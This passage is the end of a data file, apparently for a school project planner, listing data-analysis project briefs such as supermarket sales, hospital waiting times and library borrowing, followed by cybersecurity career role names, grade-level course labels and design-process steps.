    "title": "Supermarket Product Sales Analysis",
    "question": "Which products and categories sell best, and how can sales data guide stock and pricing?",
    "problem": "The supermarket records product sales but does not analyze them. Managers do not know which categories earn the most or how daily sales change.",
    "objectives": [
     "Collect and organize product, quantity, price, category and sales date data into a clean dataset.",
     "Analyze the data to find best-selling products, category sales, daily trends and revenue patterns.",
     "Build an interactive dashboard that shows sales by product, category and day."
    ],
    "client": "Supermarket manager",
    "whoBenefits": "Customers, managers and suppliers",
    "realLifeUse": "The supermarket can reorder fast sellers on time, reduce slow stock and plan discounts."
   },
   {
    "title": "School Transportation Analysis",
    "question": "How can bus route data show where buses are crowded or late?",
    "problem": "The school transport department records routes, passengers and times, but does not analyze them. Some buses are crowded, others are nearly empty, and delays are not tracked.",
    "objectives": [
     "Collect and organize route, passenger count, pickup, arrival time and delay data into a clean dataset.",
     "Analyze the data to find route usage, passenger distribution, delay patterns and peak periods.",
     "Build an interactive dashboard that shows bus usage and delays by route and time."
    ],
    "client": "School transport department",
    "whoBenefits": "Students, parents, drivers and the school",
    "realLifeUse": "The department can rebalance routes, add a bus where needed and fix routes with frequent delays."
   },
   {
    "title": "Hospital Pharmacy Inventory Analysis",
    "question": "How can stock data help the pharmacy avoid running out of important medicines?",
    "problem": "The pharmacy records purchases and stock but does not analyze them. Some medicines run out while others stay unused on the shelf.",
    "objectives": [
     "Collect and organize medicine name, quantity, stock level, purchase and usage date data into a clean dataset.",
     "Analyze the data to find fast-moving medicines, stock levels, reorder patterns and inventory trends.",
     "Build an interactive dashboard that shows medicine stock and usage."
    ],
    "client": "Hospital pharmacy manager",
    "whoBenefits": "Patients, pharmacists and doctors",
    "realLifeUse": "The pharmacy can set reorder points, avoid shortages and reduce waste from expired medicines."
   },
   {
    "title": "Hotel Occupancy Analysis",
    "question": "How can room and booking data show when the hotel is full and when it is empty?",
    "problem": "The hotel records bookings but does not study occupancy over time. Managers cannot easily see which room types are in demand or which periods are quiet.",
    "objectives": [
     "Collect and organize room, booking, check-in/out date, room type and occupancy data into a clean dataset.",
     "Analyze the data to find occupancy rates, room-type demand, peak periods and booking trends.",
     "Build an interactive dashboard that shows hotel occupancy by room type and date."
    ],
    "client": "Hotel management",
    "whoBenefits": "Guests, hotel managers and staff",
    "realLifeUse": "Managers can set better prices, plan offers for quiet periods and schedule staff for busy seasons."
   },
   {
    "title": "Airline Passenger Data Analysis",
    "question": "How can flight data show which routes are popular and where delays and cancellations happen?",
    "problem": "The airline records flights, passengers, delays and cancellations, but does not analyze them together. It is hard to see which routes have high demand or frequent problems.",
    "objectives": [
     "Collect and organize flight, destination, passenger, date, delay and cancellation data into a clean dataset.",
     "Analyze the data to find passenger volume, route demand, delays and cancellation patterns.",
     "Build an interactive dashboard that shows passengers and delays by route and date."
    ],
    "client": "Airline operations and planning team",
    "whoBenefits": "Passengers, airline staff and managers",
    "realLifeUse": "The airline can add flights on busy routes, fix routes with frequent delays and improve passenger satisfaction."
   },
   {
    "title": "Teacher Attendance Analysis",
    "question": "How can teacher attendance data show absence patterns so lessons are covered better?",
    "problem": "The school records teacher attendance but does not analyze it. Leaders cannot easily see which departments or months have the most absences, so cover is arranged at the last minute.",
    "objectives": [
     "Collect and organize attendance dates, departments and status into a clean dataset (no teacher names).",
     "Analyze the data to find attendance rates, absence patterns, department comparisons and monthly trends.",
     "Build an interactive dashboard that shows teacher attendance by department and month."
    ],
    "client": "School administration and head of school",
    "whoBenefits": "Students, teachers and school leaders",
    "realLifeUse": "Leaders can plan cover teachers early, spot busy absence periods and keep lessons running smoothly."
   },
   {
    "title": "Hospital Medicine Usage Analysis",
    "question": "Which medicines does each department use most, and how can this guide ordering?",
    "problem": "The hospital records medicines used by departments but does not analyze the data. Managers do not know which medicines have the highest demand or how usage changes by month.",
    "objectives": [
     "Collect and organize medicine name, quantity used, department and usage date data into a clean dataset.",
     "Analyze the data to find medicine demand, department usage, monthly trends and high-use medicines.",
     "Build an interactive dashboard that shows medicine usage by department and month."
    ],
    "client": "Hospital pharmacy and procurement team",
    "whoBenefits": "Patients, doctors, nurses and pharmacists",
    "realLifeUse": "The hospital can order the right quantities, prepare for seasonal demand and control costs."
   },
   {
    "title": "Bus Passenger Analysis",
    "question": "How can passenger counts show which routes and times need more buses?",
    "problem": "The bus system records passenger numbers but does not analyze them. Planners cannot easily see which routes, stops and times are overcrowded.",
    "objectives": [
     "Collect and organize route, passenger count, date, time and boarding location data into a clean dataset.",
     "Analyze the data to find route demand, busy times, passenger trends and location comparisons.",
     "Build an interactive dashboard that shows passengers by route, stop and time."
    ],
    "client": "Bus company planners and operations managers",
    "whoBenefits": "Passengers, drivers and the bus company",
    "realLifeUse": "Planners can add buses at busy times, adjust timetables and remove low-demand trips."
   },
   {
    "title": "School Facility Usage Analysis",
    "question": "How can booking data show which school facilities are used most and which are underused?",
    "problem": "The school records bookings for rooms, labs and halls, but does not analyze them. Some facilities are always full while others are rarely used.",
    "objectives": [
     "Collect and organize room, lab and hall bookings, times, durations and departments into a clean dataset.",
     "Analyze the data to find most-used facilities, peak hours and utilization rates.",
     "Build an interactive dashboard that shows facility usage by place, time and department."
    ],
    "client": "School administration",
    "whoBenefits": "Teachers, students and school leaders",
    "realLifeUse": "The school can improve timetables, share facilities fairly and decide where new spaces are needed."
   },
   {
    "title": "Banking Transaction Analysis",
    "question": "How can transaction data show customer activity patterns across branches and accounts?",
    "problem": "The bank records many transactions but does not study them together. Managers cannot easily see which branches and transaction types are busiest.",
    "objectives": [
     "Collect and organize transaction type, amount, date, branch and account category data into a clean dataset (no account numbers or names).",
     "Analyze the data to find transaction trends, branch activity and transaction categories.",
     "Build an interactive dashboard that shows transactions by branch, type and date."
    ],
    "client": "Bank branch and operations managers",
    "whoBenefits": "Customers, bank staff and managers",
    "realLifeUse": "The bank can staff branches for busy days, improve services that customers use most and spot unusual activity trends."
   },
   {
    "title": "E-Commerce Sales Analysis",
    "question": "Which products and order patterns drive online sales, and how can the store grow them?",
    "problem": "The online store records orders but does not analyze them. The owner does not know which products are in demand or when customers order most.",
    "objectives": [
     "Collect and organize product, order, quantity, price, customer group and date data into a clean dataset (no customer names).",
     "Analyze the data to find sales trends, product demand, order patterns and revenue.",
     "Build an interactive dashboard that shows online sales by product and date."
    ],
    "client": "Online store owner and marketing team",
    "whoBenefits": "Customers, owners and delivery staff",
    "realLifeUse": "The store can promote high-demand products, time its offers well and keep the right stock."
   },
   {
    "title": "Public Transportation Usage Analysis",
    "question": "How can ridership data show which routes and stations are busiest?",
    "problem": "The bus and metro system records passengers, but the data is not analyzed. Planners cannot easily see popular routes, peak hours or crowded stations.",
    "objectives": [
     "Collect and organize route, passenger count, date, time and station data into a clean dataset.",
     "Analyze the data to find route popularity, peak hours and passenger trends.",
     "Build an interactive dashboard that shows ridership by route, station and hour."
    ],
    "client": "Public transport authority",
    "whoBenefits": "Commuters, drivers and city planners",
    "realLifeUse": "The authority can increase service at peak hours, improve crowded stations and plan new routes."
   },
   {
    "title": "Classroom Usage Analysis",
    "question": "How can usage data show how well classrooms are used?",
    "problem": "The school has many classrooms, but nobody analyzes how often they are occupied. Some rooms are overcrowded or empty at certain times.",
    "objectives": [
     "Collect and organize classroom, class, usage time, occupancy and subject data into a clean dataset.",
     "Analyze the data to find room usage, busy periods, occupancy patterns and class comparisons.",
     "Build an interactive dashboard that shows classroom usage by room and period."
    ],
    "client": "School timetable coordinator and administration",
    "whoBenefits": "Students, teachers and school leaders",
    "realLifeUse": "The school can improve timetables, balance room use and plan for new classes."
   },
   {
    "title": "Patient Admission Analysis",
    "question": "How can admission data show which departments and periods are busiest?",
    "problem": "The hospital records admissions but does not analyze trends. Managers cannot easily see which departments have rising admissions or when the busiest periods are.",
    "objectives": [
     "Collect and organize admission date, department, patient count and discharge date data into a clean dataset (no patient names).",
     "Analyze the data to find admission trends, department workload and busy periods.",
     "Build an interactive dashboard that shows admissions by department and date."
    ],
    "client": "Hospital administration and department heads",
    "whoBenefits": "Patients, doctors, nurses and managers",
    "realLifeUse": "The hospital can plan staff and beds ahead for busy periods and give more support to high-workload departments."
   },
   {
    "title": "Parking Usage Analysis",
    "question": "How can entry and exit data show when and where parking is busiest?",
    "problem": "The parking facility records vehicle entries and exits but does not analyze them. Drivers find areas full at certain times while other areas are empty.",
    "objectives": [
     "Collect and organize entry time, exit time, vehicle count and parking area data into a clean dataset (no plate numbers).",
     "Analyze the data to find busy periods, parking area usage and daily and weekly patterns.",
     "Build an interactive dashboard that shows parking usage by area and time."
    ],
    "client": "Parking facility manager",
    "whoBenefits": "Drivers, visitors and facility staff",
    "realLifeUse": "The manager can guide drivers to free areas, plan staff and set better opening or pricing rules."
   },
   {
    "title": "School Event Participation Analysis",
    "question": "Which school events attract the most participants, and why?",
    "problem": "The activities department organizes many events but does not analyze attendance. Planners do not know which events and categories are popular.",
    "objectives": [
     "Collect and organize event name, date, participant number, category and location data into a clean dataset.",
     "Analyze the data to find popular events, participation trends, category comparisons and venue usage.",
     "Build an interactive dashboard that shows event participation by category and date."
    ],
    "client": "School activities department",
    "whoBenefits": "Students, teachers and event organizers",
    "realLifeUse": "The department can plan more of the popular events, choose better venues and dates and improve participation."
   },
   {
    "title": "Warehouse Inventory Analysis",
    "question": "How can stock data help the warehouse avoid shortages and overstock?",
    "problem": "The warehouse records stock coming in and going out but does not analyze movement. Some products run out while others sit unused.",
    "objectives": [
     "Collect and organize product, stock level, incoming/outgoing quantity and date data into a clean dataset.",
     "Analyze the data to find stock movement, fast-moving products, low-stock items and inventory trends.",
     "Build an interactive dashboard that shows stock levels and movement by product."
    ],
    "client": "Warehouse manager",
    "whoBenefits": "Warehouse staff, suppliers and customers",
    "realLifeUse": "The warehouse can reorder on time, reduce storage cost and deliver orders faster."
   },
   {
    "title": "Cinema Ticket Sales Analysis",
    "question": "Which movies, genres and showtimes sell the most tickets?",
    "problem": "The cinema records ticket sales but does not analyze them. Managers do not know which genres and showtimes are most popular.",
    "objectives": [
     "Collect and organize movie, genre, tickets sold, showtime, date and ticket price data into a clean dataset.",
     "Analyze the data to find popular movies, genre demand, showtime performance and sales trends.",
     "Build an interactive dashboard that shows ticket sales by movie, genre and showtime."
    ],
    "client": "Cinema manager",
    "whoBenefits": "Moviegoers, cinema staff and the owner",
    "realLifeUse": "The cinema can choose the right movies and showtimes, plan staff and promote quiet shows."
   },
   {
    "title": "Electricity Consumption Analysis",
    "question": "How can usage data show where and when the building uses the most electricity?",
    "problem": "The facility pays electricity bills but does not analyze its consumption. Managers do not know which rooms or equipment use the most energy or when peaks happen.",
    "objectives": [
     "Collect and organize daily consumption, room, equipment, date and usage period data into a clean dataset.",
     "Analyze the data to find consumption trends, peak usage, room comparisons and energy patterns.",
     "Build an interactive dashboard that shows electricity use by room and time."
    ],
    "client": "Facility manager",
    "whoBenefits": "The school or building, staff and the environment",
    "realLifeUse": "The manager can switch off unused equipment, plan energy-saving actions and reduce the electricity bill."
   },
   {
    "title": "School Exam Results Analysis",
    "question": "How can exam results show strengths and weaknesses across subjects and classes?",
    "problem": "The school records exam scores but does not compare them across subjects, classes and exam dates. Teachers cannot easily see where students struggle.",
    "objectives": [
     "Collect and organize exam subject, student score, grade, class and exam date data into a clean dataset (no student names).",
     "Analyze the data to find average scores, subject comparisons, class performance and grade trends.",
     "Build an interactive dashboard that shows exam results by subject, class and grade."
    ],
    "client": "School academic leaders and subject teachers",
    "whoBenefits": "Students, teachers and parents",
    "realLifeUse": "Teachers can plan revision for weak topics, compare classes fairly and set realistic targets."
   },
   {
    "title": "Hotel Guest Services Analysis",
    "question": "How can guest request data show which services are most needed and how fast the hotel responds?",
    "problem": "The hotel records guest requests but does not analyze them. Managers do not know which services are used most or which departments respond slowly.",
    "objectives": [
     "Collect and organize guest request, service type, date, response time and department data into a clean dataset (no guest names).",
     "Analyze the data to find popular services, service demand and response-time patterns.",
     "Build an interactive dashboard that shows service requests and response times by department."
    ],
    "client": "Hotel guest services manager",
    "whoBenefits": "Guests, hotel staff and managers",
    "realLifeUse": "The hotel can staff busy services, shorten response times and improve guest satisfaction."
   },
   {
    "title": "Sports Facility Usage Analysis",
    "question": "How can booking data show when sports facilities are busy or free?",
    "problem": "The sports department records bookings but does not analyze them. Some facilities are overbooked at certain times while others are rarely used.",
    "objectives": [
     "Collect and organize facility, booking, date, time, user and activity data into a clean dataset.",
     "Analyze the data to find facility demand, busy periods and activity comparisons.",
     "Build an interactive dashboard that shows facility usage by place, time and activity."
    ],
    "client": "School sports department",
    "whoBenefits": "Students, coaches and sports staff",
    "realLifeUse": "The department can improve timetables, share facilities fairly and plan new activities for free times."
   },
   {
    "title": "School Resource & Equipment Usage Analysis",
    "question": "How can usage and maintenance records show which equipment is used most and needs repair most often?",
    "problem": "The school records equipment use and maintenance but does not analyze it. Some devices are overused and break often, while others are rarely used.",
    "objectives": [
     "Collect and organize equipment type, usage and maintenance record data into a clean dataset.",
     "Analyze the data to find most-used equipment, maintenance frequency and utilization trends.",
     "Build an interactive dashboard that shows equipment usage and maintenance by type."
    ],
    "client": "School IT or resources department",
    "whoBenefits": "Students, teachers and IT staff",
    "realLifeUse": "The department can plan repairs and replacements, buy more of the most needed items and share equipment fairly."
   },
   {
    "title": "Hospital Waiting Time Analysis",
    "question": "How can arrival and service times show where patients wait longest?",
    "problem": "The hospital records patient arrival and service times but does not analyze waiting. Long waits are known from complaints, not from data.",
    "objectives": [
     "Collect and organize department, arrival time, waiting time, service time and date data into a clean dataset (no patient names).",
     "Analyze the data to find average waiting time, department comparisons and peak periods.",
     "Build an interactive dashboard that shows waiting times by department and hour."
    ],
    "client": "Hospital service quality manager",
    "whoBenefits": "Patients, doctors and hospital staff",
    "realLifeUse": "The hospital can add staff at peak times, redesign queues and reduce long waits."
   },
   {
    "title": "Hotel Room Booking Analysis",
    "question": "How can booking records show which rooms and dates are in highest demand?",
    "problem": "The hotel records bookings but does not analyze them. Managers cannot easily see room demand, booking trends or cancellations.",
    "objectives": [
     "Collect and organize room type, booking, check-in/out date and booking status data into a clean dataset.",
     "Analyze the data to find room demand, booking trends and occupancy patterns.",
     "Build an interactive dashboard that shows bookings by room type, date and status."
    ],
    "client": "Hotel reservations manager",
    "whoBenefits": "Guests, reservation staff and hotel managers",
    "realLifeUse": "The hotel can set prices by demand, plan offers for low-demand rooms and reduce cancellations."
   },
   {
    "title": "Library Book Borrowing Analysis",
    "question": "Which books and categories do students borrow most, and when?",
    "problem": "The school library records borrowing but does not study reading habits. Librarians do not know which categories and student groups borrow the most.",
    "objectives": [
     "Collect and organize book title, category, borrowing date, return date and student group data into a clean dataset (no student names).",
     "Analyze the data to find most borrowed books, popular categories and monthly borrowing trends.",
     "Build an interactive dashboard that shows borrowing by book, category and month."
    ],
    "client": "School librarian",
    "whoBenefits": "Students, teachers and library staff",
    "realLifeUse": "The librarian can buy popular books, run reading campaigns in low-use months and encourage reading in quiet groups."
   },
   {
    "title": "Restaurant Customer Analysis",
    "question": "How can customer visit data show when the restaurant is busiest and how much customers spend?",
    "problem": "The restaurant counts customers but does not analyze visits. Managers do not know the busiest meal periods or the average order value.",
    "objectives": [
     "Collect and organize customer visit, date, meal period, customer count and order value data into a clean dataset (no customer names).",
     "Analyze the data to find customer trends, busy periods, meal-period patterns and average orders.",
     "Build an interactive dashboard that shows customers and order values by day and meal period."
    ],
    "client": "Restaurant manager",
    "whoBenefits": "Customers, waiters and the owner",
    "realLifeUse": "The manager can staff busy periods, plan offers for quiet times and improve service."
   },
   {
    "title": "Computer Lab Usage Analysis",
    "question": "How can booking data show when the computer lab is busy and how well it is used?",
    "problem": "The school records lab bookings but does not analyze them. Some periods are overbooked while many computers sit unused at other times.",
    "objectives": [
     "Collect and organize lab booking, class, date, usage time and student count data into a clean dataset.",
     "Analyze the data to find lab utilization, busy periods, class usage and computer demand.",
     "Build an interactive dashboard that shows lab usage by class, day and period."
    ],
    "client": "School computer studies department and IT coordinator",
    "whoBenefits": "Students, teachers and IT staff",
    "realLifeUse": "The school can improve lab timetables, plan new computers or maintenance and give fair access to all classes."
   }
  ],
  "cyberRoles": [
   "SOC Analyst",
   "Penetration Tester",
   "Security Engineer",
   "Incident Responder",
   "Digital Forensics Analyst",
   "Threat Intelligence Analyst",
   "Vulnerability Analyst",
   "GRC Analyst",
   "Network Security Administrator",
   "Cloud Security Specialist"
  ],
  "courses": [
   {
    "label": "G10-COMPUTER STUDIES",
    "projects": [
     "Smart Home Security System",
     "Fire Alarm and Emergency Warning System"
    ]
   },
   {
    "label": "GRADE 10-CYBERSECURITY",
    "projects": "cyberRoles"
   },
   {
    "label": "GRADE-11-COMPUTER STUDIES",
    "projects": "plannerList"
   },
   {
    "label": "GRADE-11-CYBERSECURITY",
    "projects": "cyberRoles"
   },
   {
    "label": "GRADE-12-CYBERSECURITY",
    "projects": "cyberRoles"
   }
  ],
  "designSteps": {
   "Begin": [
    "Start the project",
    "Receive the project brief",
    "Meet the client",
    "Choose the project idea"
   ],
   "Planning": [
    "Identify the problem",
    "Define the project goal",
    "Set project objectives",
    "List project requirements",
    "Plan tasks and timeline",
    "Create the Gantt chart",
    "Assign time and resources"
   ],
   "Research": [
    "Gather client requirements",
    "Research existing solutions",
    "Collect background information",
    "Study similar projects",
    "Survey users for needs",
    "List components and tools"
   ],
   "Design": [
    "Sketch the initial design",
    "Draw the block diagram",
    "Design the user interface",
    "Choose components and software",
    "Plan the data structure",
    "Review design with teacher"
   ],
   "Development": [
    "Build the prototype",
    "Connect the hardware parts",
    "Write the program code",
    "Upload code to device",
    "Collect and organize data",
    "Create the dashboard visuals"
   ],
   "Testing": [
    "Does the system work?",
    "Does it meet requirements?",
    "Do all tests pass?",
    "Is the data accurate?",
    "Are users satisfied?"
   ],
   "Evaluation": [
    "Compare results with objectives",
    "Analyze the test results",
    "Collect user feedback",
    "List strengths and weaknesses",
    "Suggest future improvements"
   ],
   "Presentation": [
    "Prepare presentation slides",
    "Demonstrate the working project",
    "Present findings and results",
    "Submit the final report",
    "Share project with client"
   ],
   "Finish": [
    "End the project",
    "Project complete",
    "Submit final version of project"
   ]
  }
 }
};
